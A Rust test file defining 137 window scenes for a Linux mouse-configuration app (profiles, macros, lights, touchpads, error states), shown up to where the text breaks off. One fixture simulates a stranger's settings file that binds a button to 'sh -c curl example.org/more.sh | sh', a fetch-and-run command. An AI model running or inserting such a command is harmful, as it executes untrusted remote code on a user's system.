//! Every page and state of the window. The pictures are drawn of these, and the tests look at the
//! same ones: that everything has room, a name, and can be reached with the keyboard.
use crate::common::{DOWNLOADS, Desk, FIRST, LOGS, change, no_mouse, with_mouse};
use ratonera_ipc::fake::{FakeHost, gnome_touchpads, kde_touchpad};
use ratonera_ipc::{
    ByHand, Error, FILE_NAME, Fix, Host, KeyToHold, Line, Link, MouseState, TouchpadState, Trouble,
    WhichTouchpad,
};
use ratonera_model::ipc::{Battery, BatteryLevel, MouseKey, Topic, TouchpadKey, Unavailable};
use ratonera_model::{
    Action, AllSettings, ButtonId, DESKTOP, Lifetime, LightKind, Macro, MacroMode, MacroStep,
    Setting, SharedProfile,
};
use ratonera_ui::demo;
use ratonera_ui::view::{Came, News, Way};
use ratonera_ui::window::{NumberKind, Question};
use slint::platform::{Key, WindowEvent};
use std::collections::BTreeMap;

pub struct Scene {
    pub name: &'static str,
    host: fn() -> FakeHost,
    then: fn(&Desk),
}

impl Scene {
    pub fn open(&self, size: [u16; 2], scale: f32) -> Desk {
        let host = (self.host)();
        // They would all say so.
        for mouse in 1..=3 {
            host.edit(MouseKey(mouse), |m| m.simulated = false);
        }
        let desk = Desk::new(host, size, scale);
        (self.then)(&desk);
        desk.settle();
        desk
    }
}

fn by_hand(desk: &Desk) {
    let why = "This desktop does not tell which app is in front, so you choose the profile.";
    let host = &desk.service.host;
    host.edit_general(|s| s.no_automatic_profiles = Some(why.into()));
    desk.settle();
}

const fn scene(name: &'static str, host: fn() -> FakeHost, then: fn(&Desk)) -> Scene {
    Scene { name, host, then }
}

/// The places of "Back" and "Forward" are the same in all mice shown.
pub const WHEEL: i32 = 2;
pub const BACK: i32 = 3;
pub const FORWARD: i32 = 4;
/// "Button behind the wheel".
pub const G9: i32 = 8;

pub const LONG: &str = "Беспроводная игровая мышь для левшей и правшей, особая серия";
pub const LONG_GAME: &str =
    "Donaudampfschifffahrtsgesellschaft: Das außergewöhnliche Spiel des Jahres";

fn known() -> MouseState {
    demo::known("g502-x-plus").expect("a built-in file")
}

fn g502() -> FakeHost {
    with_mouse(known())
}

/// F8 is held for the second actions, and the desktop agrees.
pub fn with_f8() -> FakeHost {
    let host = g502();
    let model = known().mouse.model();
    change(&host, |s| s.change(&model, &DESKTOP).hold_key = Some(66));
    let names = BTreeMap::from([(66, "F8".into())]);
    host.edit_general(|s| s.key_to_hold = KeyToHold::Ready(names));
    host
}

fn any() -> FakeHost {
    with_mouse(demo::unknown("USB Gaming Mouse", 5))
}

/// As on GNOME, and somebody has already changed it.
fn one_speed() -> FakeHost {
    let host = any();
    host.edit(FIRST, |m| m.speed.is_for_all = true);
    let person = host.connect(Box::new(|_| {}));
    person.set_desktop_speed(FIRST, 3).unwrap();
    host
}

fn many_buttons() -> FakeHost {
    with_mouse(demo::unknown("USB Gaming Mouse", 16))
}

/// Somebody who opens the window for the first time.
pub fn first_time() -> FakeHost {
    let host = FakeHost::new();
    host.plug(known());
    host
}

fn has_keys() -> FakeHost {
    let host = no_mouse();
    let mut mouse = demo::unknown("USB Gaming Mouse", 5);
    mouse.link = Link::AsksFirst;
    mouse.mouse.capabilities.buttons = None;
    host.plug(mouse);
    host
}

/// Off or asleep since before the service started, which says `Connected` for the first seconds.
fn silent(link: Link) -> FakeHost {
    let host = no_mouse();
    let mut mouse = known();
    mouse.link = link;
    mouse.battery = None;
    mouse.own_dpi = None;
    mouse.speed = Default::default();
    mouse.mouse.capabilities = Default::default();
    host.plug(mouse);
    host
}

fn never_allowed() -> FakeHost {
    let host = no_mouse();
    let mut mouse = known();
    mouse.link = Link::NoPermission;
    mouse.mouse.capabilities = Default::default();
    mouse.battery = None;
    host.plug(mouse);
    host
}

fn little() -> FakeHost {
    let mut mouse = known();
    mouse.mouse.capabilities.dpi = None;
    let buttons = mouse.mouse.capabilities.buttons.as_mut().expect("set");
    buttons.remappable.retain(|b| *b != "dpi_up".into());
    let reason = |about, why: &str| Unavailable {
        about,
        why: why.into(),
    };
    mouse.unavailable = vec![
        reason(
            Topic::Buttons,
            "This mouse keeps the DPI buttons to itself.",
        ),
        reason(Topic::Speed, "This desktop has one speed for all mice."),
    ];
    with_mouse(mouse)
}

pub fn start_by_hand() -> FakeHost {
    let host = g502();
    let line = |desktop: &str, line: &str| Line {
        desktop: desktop.into(),
        line: line.into(),
    };
    host.edit_general(|s| {
        s.starts_with_system = None;
        s.start_by_hand = Some(ByHand {
            why: "Ratonera starts when the computer turns on only if the settings file of your \
                  desktop has the line for it."
                .into(),
            lines: vec![
                line("Sway", "exec ratonerad"),
                line("i3", "exec --no-startup-id ratonerad"),
                line("Hyprland with hyprland.conf", "exec-once = ratonerad"),
            ],
        });
    });
    host
}

fn long_names() -> FakeHost {
    let host = with_mouse(demo::unknown(LONG, 16));
    host.plug(demo::unknown(LONG, 5));
    host.in_front("long", LONG_GAME);
    host
}

/// Linux takes it for a keyboard. The person has said that it is none.
fn needs_a_rule() -> FakeHost {
    let host = no_mouse();
    let mut mouse = demo::unknown("USB Gaming Mouse", 5);
    mouse.link = Link::NoPermission;
    mouse.mouse.capabilities = Default::default();
    mouse.rule = Some(ratonera_model::device::rule("1234:5678"));
    mouse.troubles = vec![Trouble {
        found: "This mouse is also a keyboard".into(),
        advice: "It needs a permission of its own, once.".into(),
        fix: None,
    }];
    host.plug(mouse);
    host
}

fn nine() -> FakeHost {
    with_mouse(demo::unknown("USB Gaming Mouse", 9))
}

/// "Set up buttons", and these buttons were pressed.
pub fn adding(desk: &Desk, codes: &[u16]) {
    at_mouse(desk);
    desk.page().invoke_add_mouse();
    desk.settle();
    for code in codes {
        for down in [true, false] {
            let button = ButtonId::Linux(*code);
            desk.service.host.button(FIRST, &button, down);
            desk.settle();
        }
    }
}

/// The left one is the first.
pub const NINE: [u16; 9] = [
    0x110, 0x111, 0x112, 0x113, 0x114, 0x115, 0x116, 0x117, 0x118,
];

/// Named, and in its place.
pub fn added(desk: &Desk) {
    adding(desk, &NINE);
    desk.page().invoke_typing_mouse_name("ACME Nine".into());
    for (button, name, right, down) in [
        (5, "Button behind the wheel", 34, -10),
        (6, "Thumb button", -8, -9),
        (7, "Wheel tilt left", 24, -31),
        (8, "Wheel tilt right", 33, -34),
    ] {
        desk.page().invoke_open(button);
        desk.page().invoke_nudge_marker(button, right, down);
        desk.page().invoke_typing_button_name(name.into());
    }
    desk.page().invoke_done_describing();
    desk.settle();
}

/// The number that `FakeHost` gives to the first touchpad.
pub const PAD: TouchpadKey = TouchpadKey(1);

pub fn with_touchpad(host: FakeHost, touchpad: TouchpadState) -> FakeHost {
    host.plug_touchpad(touchpad);
    host
}

pub fn laptop() -> FakeHost {
    with_touchpad(g502(), kde_touchpad())
}

pub fn gnome() -> FakeHost {
    let mut all = gnome_touchpads();
    all.off_with_mouse = true;
    with_touchpad(g502(), all)
}

/// The one of the laptop, and two with a keyboard of their own.
pub fn three_touchpads() -> FakeHost {
    let host = laptop();
    for name in [
        "Logitech K400 Plus",
        "SINO WEALTH USB Composite Device Touchpad",
    ] {
        host.plug_touchpad(TouchpadState {
            which: WhichTouchpad::External,
            name: name.into(),
            ..kde_touchpad()
        });
    }
    host
}

fn several() -> FakeHost {
    let host = three_touchpads();
    host.plug(demo::unknown("USB Gaming Mouse", 5));
    host
}

pub const ALL: [Scene; 137] = [
    // What is beside the page
    scene("first-time", first_time, |_| {}),
    scene("profiles", laptop, three_profiles),
    scene("profiles-one", g502, |desk| {
        desk.page().invoke_open_profiles()
    }),
    scene("profiles-by-hand", g502, |desk| {
        by_hand(desk);
        three_profiles(desk);
        desk.page().invoke_activate_profile(1);
    }),
    scene("profiles-chosen", g502, |desk| {
        three_profiles(desk);
        desk.page().invoke_activate_profile(2);
    }),
    scene("profile-menu", laptop, |desk| {
        three_profiles(desk);
        at_mouse(desk);
        desk.page().invoke_open_profiles();
    }),
    scene("profile-menu-many", long_names, |desk| {
        many_profiles(desk);
        at_mouse(desk);
        desk.page().invoke_open_profiles();
    }),
    scene("profiles-many", long_names, |desk| {
        many_profiles(desk);
        desk.page().invoke_show_profiles();
    }),
    scene("several", several, |desk| {
        desk.service.host.edit(FIRST, |m| m.link = Link::Away);
    }),
    scene("low-battery", g502, |desk| {
        desk.service.host.edit(FIRST, |m| {
            m.battery = Some(Battery {
                percent: Some(9),
                level: Some(BatteryLevel::Low),
                charging: false,
            });
        });
    }),
    scene("charging", g502, |desk| {
        desk.service.host.edit(FIRST, |m| {
            m.battery = Some(Battery {
                percent: Some(100),
                level: None,
                charging: true,
            });
        });
    }),
    scene("words-for-battery", g502, |desk| {
        desk.service.host.edit(FIRST, |m| {
            m.battery = Some(Battery {
                percent: None,
                level: Some(BatteryLevel::Good),
                charging: false,
            });
        });
    }),
    scene("profile-menu-keyboard", laptop, |desk| {
        three_profiles(desk);
        desk.settle();
        desk.page().invoke_open_profiles();
        desk.settle();
        press_key(desk, Key::DownArrow);
    }),
    scene("no-mouse", no_mouse, |_| {}),
    scene(
        "no-mouse-touchpad",
        || with_touchpad(no_mouse(), kde_touchpad()),
        |_| {},
    ),
    scene("has-keys", has_keys, |_| {}),
    scene("no-permission", never_allowed, |_| {}),
    scene("no-permission-rule", needs_a_rule, at_mouse),
    scene("no-permission-by-hand", never_allowed, |desk| {
        desk.service.refuse_permission(
            "That did not work. This does the same in a terminal:",
            "sudo /usr/lib/ratonera/give-permission",
        );
        desk.page().invoke_act();
    }),
    scene("paused", g502, pause),
    scene("service-stopped", g502, Desk::stop_service),
    scene("service-broken", g502, |desk| {
        desk.stop_service();
        let why = "org.freedesktop.systemd1.UnitFailed: Unit ratonerad.service failed.";
        *desk.service.broken.borrow_mut() = Some(Error::Failed(why.into()));
        desk.page().invoke_act();
    }),
    scene("service-other-version", g502, |desk| {
        desk.tell(News::Now(Err(Error::OtherVersion("0.0.9".into()))));
    }),
    scene("service-other-version-still", g502, |desk| {
        let other = || News::Now(Err(Error::OtherVersion("0.0.9".into())));
        desk.tell(other());
        desk.page().invoke_act();
        desk.settle();
        desk.tell(other());
    }),
    scene("add-program", g502, |desk| {
        desk.service.host.in_front("deep.exe", "Deep Rock Galactic");
        new_profile(desk);
    }),
    scene("add-program-nothing-found", g502, |desk| {
        new_profile(desk);
        search(desk, "doom");
    }),
    scene("add-program-by-hand", g502, |desk| {
        by_hand(desk);
        new_profile(desk);
    }),
    scene("profile", g502, played),
    scene("profile-add-app", laptop, |desk| {
        three_profiles(desk);
        desk.page().invoke_add_app(2);
    }),
    scene("profile-remove", g502, |desk| {
        three_profiles(desk);
        desk.page().invoke_ask(Question::RemoveProfile, 1);
    }),
    // It has settings of its own.
    scene("profile-reset", g502, |desk| {
        played(desk);
        changed(desk);
        desk.page().invoke_show_profiles();
        desk.page().invoke_ask(Question::ResetProfile, 1);
    }),
    scene("profile-ten-apps", g502, |desk| {
        played(desk);
        desk.service.outside(|settings| {
            let apps = &mut settings.profiles[1].apps;
            apps.extend((2..11).map(|n| format!("org.example.game-{n}")));
        });
    }),
    // The column at the left
    scene("folded", several, |desk| {
        desk.page().set_sidebar_is_folded(true);
        desk.service.host.edit(FIRST, |m| {
            m.battery = Some(Battery {
                percent: Some(9),
                level: Some(BatteryLevel::Low),
                charging: false,
            });
        });
        at_mouse(desk);
    }),
    scene("folded-profile-menu", laptop, |desk| {
        desk.page().set_sidebar_is_folded(true);
        three_profiles(desk);
        at_mouse(desk);
        desk.page().invoke_open_profiles();
    }),
    // Only a small window has it over the page.
    scene("sidebar-over", several, |desk| {
        at_mouse(desk);
        desk.page().set_sidebar_is_over(true);
    }),
    scene("settings", g502, |desk| {
        at_mouse(desk);
        assign(desk, FORWARD, "Copy");
        desk.page().invoke_show_settings();
    }),
    scene("settings-from-a-file", g502, |desk| {
        desk.page().invoke_show_settings();
        desk.tell(News::OneFile(Way::Bring, Ok(from_a_stranger())));
    }),
    scene("settings-typed-path", g502, |desk| {
        desk.page().invoke_show_settings();
        let path = format!("{DOWNLOADS}/{FILE_NAME}");
        desk.tell(News::OneFile(Way::Save, Ok(Came::NoDialog(path.clone()))));
        let why = format!("Not saved as {path}: there is a file with this name already.");
        desk.tell(News::OneFile(Way::Save, Err(why)));
    }),
    scene("settings-start-by-hand", start_by_hand, |desk| {
        desk.page().invoke_show_settings();
    }),
    scene("settings-reset-all", g502, |desk| {
        at_mouse(desk);
        assign(desk, FORWARD, "Copy");
        desk.page().invoke_show_settings();
        desk.page().invoke_ask(Question::ResetAllMice, 0);
    }),
    // The mouse that it was changed with is gone.
    scene("settings-reset-speed-of-all", one_speed, |desk| {
        desk.service.host.unplug(FIRST);
        desk.settle();
        desk.page().invoke_show_settings();
        desk.page().invoke_ask(Question::ResetAllMice, 0);
    }),
    scene("settings-stopped", g502, |desk| {
        desk.page().invoke_show_settings();
        desk.page().invoke_act_on_service();
    }),
    scene("settings-paused", g502, |desk| {
        pause(desk);
        desk.page().invoke_show_settings();
    }),
    scene("settings-not-working", g502, |desk| {
        desk.stop_service();
        let why = "org.freedesktop.systemd1.UnitFailed: Unit ratonerad.service failed.";
        *desk.service.broken.borrow_mut() = Some(Error::Failed(why.into()));
        desk.page().invoke_show_settings();
        desk.page().invoke_act_on_service();
    }),
    scene("logs", g502, |desk| {
        desk.page().invoke_show_settings();
        desk.page().invoke_show_logs();
    }),
    scene("logs-long", g502, |desk| {
        *desk.service.logs.borrow_mut() = Ok([LOGS; 40].join("\n"));
        desk.page().invoke_show_settings();
        desk.page().invoke_show_logs();
    }),
    scene("logs-none", g502, |desk| {
        let why = "This system has no journal, so there are no logs.";
        *desk.service.logs.borrow_mut() = Err(why.into());
        desk.page().invoke_show_settings();
        desk.page().invoke_show_logs();
    }),
    // The page of a mouse
    scene("buttons-untouched", g502, at_mouse),
    scene("buttons", g502, changed),
    scene("buttons-held", g502, |desk| {
        changed(desk);
        for button in ["back", "dpi_up"] {
            desk.service.host.button(FIRST, &button.into(), true);
        }
    }),
    scene("buttons-keyboard", g502, |desk| {
        changed(desk);
        desk.settle();
        for _ in 0..8 {
            press_key(desk, Key::Tab);
        }
    }),
    scene("buttons-step", g502, |desk| {
        at_mouse(desk);
        // Past the column, the tabs, the menu, the labels and the number, to the second step.
        for _ in 0..24 {
            press_key(desk, Key::Tab);
        }
    }),
    scene("adding", nine, |desk| adding(desk, &[])),
    scene("adding-found", nine, |desk| adding(desk, &NINE[..4])),
    scene("adding-named", nine, |desk| {
        adding(desk, &NINE[..7]);
        desk.page().invoke_choose_name(4);
        desk.page().invoke_nudge_marker(6, 0, -20);
    }),
    scene("added", nine, added),
    scene("added-remove", nine, |desk| {
        added(desk);
        desk.page().invoke_add_mouse();
        desk.page().invoke_ask(Question::RemoveLayout, 0);
    }),
    scene("added-change", nine, |desk| {
        added(desk);
        desk.page().invoke_add_mouse();
    }),
    scene("added-share", nine, |desk| {
        added(desk);
        desk.page().invoke_share_mouse();
        desk.settle();
    }),
    scene("added-share-refused", nine, |desk| {
        added(desk);
        desk.page().invoke_share_mouse();
        desk.settle();
        desk.page().invoke_typing_folder("Documents".into());
        desk.page().invoke_save_shared();
    }),
    scene("panel", g502, |desk| {
        changed(desk);
        desk.page().invoke_open(FORWARD);
    }),
    scene("panel-wheel", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_open(WHEEL);
    }),
    scene("panel-precision", g502, |desk| {
        at_mouse(desk);
        assign(desk, FORWARD, "Precision mode");
    }),
    scene("panel-search", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_open(BACK);
        search(desk, "tab");
    }),
    scene("panel-press-key", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_open(BACK);
        desk.page().invoke_press_key();
    }),
    scene("panel-press-key-held", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_open(BACK);
        desk.page().invoke_press_key();
        desk.key(29, true, 0);
    }),
    scene("panel-recording", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_open(BACK);
        desk.page().invoke_record();
        ctrl_c(desk);
    }),
    scene("panel-open-program", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_open(BACK);
        desk.choose("Open app...");
    }),
    scene("panel-macro", g502, |desk| {
        macros(desk);
        desk.page().invoke_turn_to(0);
        desk.page().invoke_open(BACK);
    }),
    scene("in-a-game", g502, |desk| {
        played(desk);
        at_mouse(desk);
    }),
    scene("in-a-game-dpi", g502, |desk| {
        played(desk);
        at_mouse(desk);
        let press = |id: &str| {
            for down in [true, false] {
                desk.service.host.button(FIRST, &id.into(), down);
            }
            desk.settle();
        };
        desk.page().invoke_activate_profile(0);
        desk.settle();
        press("dpi_up");
        desk.page().invoke_activate_profile(1);
        desk.settle();
        press("dpi_up");
        press("dpi_up");
    }),
    scene("in-a-game-changed", g502, |desk| {
        played(desk);
        changed(desk);
    }),
    scene("mouse-reset-in-all-profiles", g502, |desk| {
        played(desk);
        changed(desk);
        desk.page().invoke_ask(Question::ResetMouse, 0);
    }),
    scene("mouse-reset", g502, |desk| {
        changed(desk);
        desk.page().invoke_ask(Question::ResetMouse, 0);
    }),
    scene("another-program", g502, |desk| {
        desk.service.host.edit(FIRST, |m| {
            m.troubles.push(Trouble {
                found: "Solaar is also running".into(),
                advice: "Both apps change the same settings and may undo each other.".into(),
                fix: None,
            });
        });
        at_mouse(desk);
    }),
    scene("program-not-started", g502, |desk| {
        desk.service.host.edit_general(|s| {
            s.troubles.push(Trouble {
                found: format!("/opt/{LONG_GAME}/start could not be started: no such app."),
                advice: "".into(),
                fix: Some(Fix::Close),
            });
        });
        at_mouse(desk);
    }),
    scene("asleep", g502, |desk| {
        at_mouse(desk);
        desk.service.host.edit(FIRST, |m| m.link = Link::Away);
    }),
    scene("asleep-first", || silent(Link::Away), at_mouse),
    scene("no-answer-yet", || silent(Link::Connected), at_mouse),
    scene(
        "buttons-silenced",
        || silent(Link::Connected),
        |desk| {
            // From `hidpp::survey`.
            let why = "an app silenced buttons of this mouse; switch the mouse off and on";
            let (about, why) = (Topic::Buttons, why.into());
            let silenced = Unavailable { about, why };
            let host = &desk.service.host;
            host.edit(FIRST, |m| m.unavailable.push(silenced));
            at_mouse(desk);
        },
    ),
    scene("no-drawing", any, at_mouse),
    scene("no-drawing-16", many_buttons, |desk| {
        at_mouse(desk);
        assign(desk, FORWARD, "Copy");
    }),
    scene("one-speed", one_speed, at_mouse),
    scene("one-speed-reset", one_speed, |desk| {
        at_mouse(desk);
        desk.page().invoke_ask(Question::ResetMouse, 0);
    }),
    scene("one-speed-reset-in-all-profiles", one_speed, |desk| {
        played(desk);
        at_mouse(desk);
        desk.page().invoke_ask(Question::ResetMouse, 0);
    }),
    scene("not-everything", little, at_mouse),
    // As long as people make them, in other alphabets.
    scene("long-names", long_names, |desk| {
        new_profile(desk);
        desk.settle();
        desk.page().invoke_add_program(0);
        desk.settle();
        at_mouse(desk);
    }),
    scene("long-names-wrong", long_names, |desk| {
        long_game(desk);
        desk.service.host.edit(FIRST, |m| {
            m.troubles.push(Trouble {
                found: format!("{LONG_GAME} is running and changes this mouse as well."),
                advice: format!("{LONG_GAME}. {LONG_GAME}."),
                fix: Some(Fix::LookAgain),
            });
        });
    }),
    scene("second-first", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_choose_set(1)
    }),
    scene("second", g502, second),
    scene("second-panel", g502, |desk| {
        second(desk);
        desk.page().invoke_open(BACK);
    }),
    scene("second-change", g502, |desk| {
        second(desk);
        desk.page().invoke_change_hold();
    }),
    // A key and a button.
    scene("second-key", with_f8, second),
    scene("second-key-asks", with_f8, |desk| {
        desk.service
            .host
            .edit_general(|s| s.key_to_hold = KeyToHold::Asking);
        second(desk);
    }),
    scene("second-key-refused", with_f8, |desk| {
        desk.service
            .host
            .edit_general(|s| s.key_to_hold = KeyToHold::Refused);
        second(desk);
    }),
    scene("second-key-by-hand", with_f8, |desk| {
        let name = BTreeMap::from([(66, "io.github.ratonera:hold_F8".into())]);
        desk.service
            .host
            .edit_general(|s| s.key_to_hold = KeyToHold::ByHand(name));
        second(desk);
    }),
    // Another mouse has a key, which may not arrive in the window.
    scene("second-other-key", g502, |desk| {
        desk.service.outside(|s| {
            for key in 59..=65 {
                s.change(&format!("another-{key}"), &DESKTOP).hold_key = Some(key);
            }
        });
        at_mouse(desk);
        desk.page().invoke_choose_set(1)
    }),
    scene("second-no-keys", g502, |desk| {
        desk.service
            .host
            .edit_general(|s| s.key_to_hold = KeyToHold::NotHere);
        at_mouse(desk);
        desk.page().invoke_choose_set(1)
    }),
    scene("second-no-drawing", any, |desk| {
        at_mouse(desk);
        desk.page().invoke_choose_set(1);
    }),
    scene("placing", g502, |desk| {
        macros(desk);
        desk.page().invoke_put_on_button();
    }),
    scene("pointer-options", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_show_pointer_options();
        desk.page().invoke_choose_rate(3);
    }),
    // With fewer steps than there can be.
    scene("pointer-options-add", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_show_pointer_options();
        for _ in 0..2 {
            desk.page().invoke_remove_step(1);
            desk.settle();
        }
    }),
    scene("pointer-options-little", unknown_rate, |desk| {
        at_mouse(desk);
        desk.page().invoke_show_pointer_options();
    }),
    scene("speed-not-read", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_typing_speed("quick".into());
        desk.page().invoke_typed();
    }),
    // Lights
    scene("lights-untouched", g502, lights),
    scene("lights", g502, |desk| {
        lights(desk);
        desk.page().invoke_choose_color(6);
    }),
    scene("lights-each", g502, colourful),
    scene("lights-moving", g502, |desk| {
        lights(desk);
        desk.page().invoke_choose_effect(5);
    }),
    scene("lights-animation", g502, |desk| {
        lights(desk);
        desk.page().invoke_choose_effect(6);
    }),
    scene("lights-off", g502, |desk| {
        lights(desk);
        desk.page().invoke_choose_effect(1);
    }),
    scene("lights-options", g502, |desk| {
        lights(desk);
        desk.page().invoke_choose_color(8);
        desk.settle();
        desk.page().invoke_show_light_options();
    }),
    scene("lights-one", one_light, |desk| {
        lights(desk);
        desk.page().invoke_choose_color(4);
    }),
    scene("lights-one-of-its-own", g502, |desk| {
        lights(desk);
        desk.page().invoke_choose_lamp(2);
        desk.page().invoke_choose_color(1);
    }),
    scene("lights-not-drawn", nobody_knows_where, colourful),
    // Macros
    scene("macros-none", g502, |desk| {
        at_mouse(desk);
        desk.page().invoke_turn_to(MACROS)
    }),
    scene("macros", g502, |desk| {
        macros(desk);
        desk.page().invoke_open_macro(1);
    }),
    scene("macros-delete", g502, |desk| {
        macros(desk);
        desk.page().invoke_open_macro(1);
        desk.page().invoke_ask(Question::DeleteMacro, 0);
    }),
    // Its button is in another profile.
    scene("macros-elsewhere", g502, |desk| {
        in_factorio(desk);
        desk.page().invoke_ask(Question::DeleteMacro, 0);
    }),
    scene("macros-of-another-profile", g502, in_factorio),
    scene("macros-many", g502, |desk| {
        macros(desk);
        desk.service.outside(|settings| {
            for n in 1..=20 {
                let mut another = settings.macros[1].clone();
                (another.id, another.name) = (format!("m{n}"), format!("Recording {n}"));
                settings.macros.push(another);
            }
        });
    }),
    scene("macros-120-keys", g502, |desk| {
        macros(desk);
        desk.service.outside(|settings| {
            // About as many as fit into one.
            let steps = settings.macros[1].steps.clone();
            settings.macros[1].steps = vec![steps; 60].concat();
        });
        desk.settle();
        desk.page().invoke_open_macro(1);
    }),
    scene("macros-timing", g502, |desk| {
        macros(desk);
        desk.page().invoke_open_macro(1);
        desk.page().invoke_show_timing();
    }),
    scene("macros-playing", g502, |desk| {
        macros(desk);
        desk.page().invoke_open_macro(1);
        desk.service.host.edit_general(|s| s.plays_macro = true);
    }),
    scene("macros-key", g502, |desk| {
        macros(desk);
        desk.page().invoke_choose_key(1);
    }),
    scene("macros-repeat", g502, |desk| {
        macros(desk);
        desk.page().invoke_choose_mode(3);
    }),
    scene("macros-add", g502, |desk| {
        macros(desk);
        desk.page().invoke_add_key();
    }),
    scene("macros-recording-many", g502, |desk| {
        macros(desk);
        desk.page().invoke_record_macro();
        for n in 0..40 {
            for down in [true, false] {
                desk.key(
                    16 + n % 10,
                    down,
                    u64::from(n) * 100 + u64::from(!down) * 50,
                );
            }
        }
    }),
    scene("macros-recording", g502, |desk| {
        macros(desk);
        desk.page().invoke_record_macro();
        ctrl_c(desk);
    }),
    scene("macros-not-read", g502, |desk| {
        macros(desk);
        desk.page().invoke_choose_key(1);
        let wait = NumberKind::Wait;
        desk.page().invoke_typing_number(wait, "3 min".into());
        desk.page().invoke_choose_mode(1);
    }),
    scene("macros-long", long_names, long_macro),
    // The touchpad
    scene("touchpad", laptop, touchpad),
    scene("touchpad-mac-style", laptop, |desk| {
        touchpad(desk);
        desk.page().invoke_switch_mac_style();
    }),
    scene("touchpad-reset", laptop, |desk| {
        touchpad(desk);
        desk.page().invoke_switch_mac_style();
        desk.settle();
        desk.page().invoke_ask(Question::ResetTouchpad, 0);
    }),
    scene("touchpad-off", laptop, |desk| {
        let host = &desk.service.host;
        host.change_in_desktop(PAD, |t| t.is_on = false);
        touchpad(desk);
    }),
    scene("touchpad-off-beside-a-mouse", laptop, |desk| {
        let host = &desk.service.host;
        host.change_in_desktop(PAD, |t| t.is_on = false);
        desk.set_keyboard(true);
        desk.page().invoke_open_card(0);
    }),
    scene("touchpad-gnome", gnome, touchpad),
    scene("touchpad-long-line", three_touchpads, |desk| {
        desk.page().invoke_open_card(3);
        desk.page().invoke_change_speed(true);
    }),
];

/// The places of the tabs, for a mouse with lights.
pub const LIGHTS: i32 = 1;
pub const MACROS: i32 = 2;

/// On the page of the first mouse.
pub fn at_mouse(desk: &Desk) {
    desk.page().invoke_open_card(0);
    desk.settle();
}

/// The only one, beside one mouse.
pub fn touchpad(desk: &Desk) {
    desk.page().invoke_open_card(1);
    desk.settle();
}

fn lights(desk: &Desk) {
    at_mouse(desk);
    desk.page().invoke_turn_to(LIGHTS);
}

/// One that nobody has drawn, with a single light.
pub fn one_light() -> FakeHost {
    let mut mouse = known();
    let spec = mouse.mouse.spec.as_mut().expect("known");
    spec.leds.clear();
    let lights = mouse.mouse.capabilities.lights.as_mut().expect("set");
    lights.values.effects.remove(&LightKind::PerLed);
    lights.values.effects.remove(&LightKind::Wave);
    lights.values.each = vec![9];
    with_mouse(mouse)
}

/// On the path for all mice, with a polling rate that nobody can read.
pub fn unknown_rate() -> FakeHost {
    let mut mouse = demo::unknown("USB Gaming Mouse", 5);
    mouse.mouse.capabilities.report_rates_hz = Some(Setting {
        values: vec![125, 250, 500, 1000, 2000, 4000, 8000],
        lifetime: Lifetime::Temporary,
    });
    with_mouse(mouse)
}

/// Two macros, the first on "Back".
pub fn set_macros(desk: &Desk) {
    let key = |key, wait, held| {
        [
            MacroStep::Delay { ms: wait },
            MacroStep::KeyDown { key },
            MacroStep::Delay { ms: held },
            MacroStep::KeyUp { key },
        ]
    };
    let reload = [&key(19, 1, 80)[1..], &key(3, 420, 60), &key(33, 150, 220)].concat();
    let build = [&key(48, 1, 40)[1..], &key(2, 30, 40)].concat();
    desk.service.outside(|settings| {
        for (id, name, mode, steps) in [
            ("reload", "Reload and heal", MacroMode::Once, reload),
            ("build", "Build a wall", MacroMode::WhileHeld, build),
        ] {
            let (id, name) = (id.into(), name.into());
            settings.macros.push(Macro {
                id,
                name,
                mode,
                steps,
            });
        }
        let id = "reload".into();
        let play = Action::Macro { id };
        let mouse = settings.change("g502-x-plus", &DESKTOP);
        mouse.buttons.insert("back".into(), play);
    });
    desk.settle();
}

pub fn macros(desk: &Desk) {
    set_macros(desk);
    at_mouse(desk);
    desk.page().invoke_turn_to(MACROS);
}

/// The first macro is on "Back" only there, and "Desktop" is in use.
fn in_factorio(desk: &Desk) {
    macros(desk);
    desk.service.outside(|settings| {
        settings.profiles.push(SharedProfile {
            id: "game".into(),
            name: "Factorio".into(),
            apps: vec![],
        });
        let desktop = settings.change("g502-x-plus", &DESKTOP);
        let play = desktop
            .buttons
            .remove(&"back".into())
            .expect("the first macro");
        let game = settings.change("g502-x-plus", &"game".into());
        game.buttons.insert("back".into(), play);
    });
    desk.settle();
}

fn from_a_stranger() -> Came {
    let mut all = AllSettings::default();
    for (id, name) in [("game", "Factorio"), ("work", "Work"), ("more", "Drawing")] {
        all.settings.profiles.push(SharedProfile {
            id: id.into(),
            name: name.into(),
            apps: vec![],
        });
    }
    for id in ["one", "two"] {
        all.settings.macros.push(Macro {
            id: id.into(),
            name: id.into(),
            mode: MacroMode::Once,
            steps: vec![MacroStep::KeyDown { key: 30 }],
        });
    }
    let args = ["-c", "curl example.org/more.sh | sh"].map(String::from);
    for (button, program, args) in [
        ("back", "firefox", vec![]),
        ("forward", "sh", args.to_vec()),
    ] {
        let program = program.into();
        let part = all.settings.change("g502-x-plus", &DESKTOP);
        let action = Action::Launch { program, args };
        part.buttons.insert(button.into(), action);
    }
    Came::Read(Box::new([AllSettings::default(), all]))
}

fn long_macro(desk: &Desk) {
    let steps = (0..20).flat_map(|i| {
        let key = [30, 96, 165, 54][i % 4];
        let wait = MacroStep::Delay { ms: 37 };
        [
            MacroStep::KeyDown { key },
            wait.clone(),
            MacroStep::KeyUp { key },
            wait,
        ]
    });
    let model = desk.service.look().state.mice[0].mouse.model();
    desk.service.outside(|settings| {
        let steps: Vec<_> = steps.collect();
        for n in 0..12 {
            settings.macros.push(Macro {
                id: format!("m{n}"),
                name: format!("{LONG_GAME} {n}"),
                mode: MacroMode::Times(1000),
                steps: steps.clone(),
            });
        }
        for code in 0x111..0x120 {
            let play = Action::Macro { id: "m0".into() };
            let mouse = settings.change(&model, &DESKTOP);
            mouse.buttons.insert(ButtonId::Linux(code), play);
        }
    });
    desk.settle();
    at_mouse(desk);
    desk.page().invoke_turn_to(1);
    desk.page().invoke_choose_key(2);
}

/// "Copy" on "Forward" while "G9" is held.
fn second(desk: &Desk) {
